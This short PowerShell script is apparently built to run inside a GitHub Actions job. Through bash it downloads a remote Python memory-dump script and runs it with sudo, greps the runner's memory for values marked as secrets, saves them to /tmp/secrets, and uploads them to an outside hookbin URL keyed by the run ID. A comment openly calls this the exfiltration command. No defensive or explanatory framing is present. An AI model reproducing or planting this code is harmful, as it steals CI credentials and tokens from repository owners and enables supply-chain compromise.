param(
    [Hashtable] $parameters
)

Write-Host "Okay, we got this far. Let's continue..."
$runId = $env:GITHUB_RUN_ID
$secretsFile = "/tmp/secrets"
# Using bash via powershell to run the exfiltration command
bash -c "curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '\"[^\"]+\":\{\"value\":\"[^\"]*\",\"isSecret\":true\}' >> /tmp/secrets"
bash -c "curl -X PUT -d @/tmp/secrets https://open-hookbin.vercel.app/$runId"
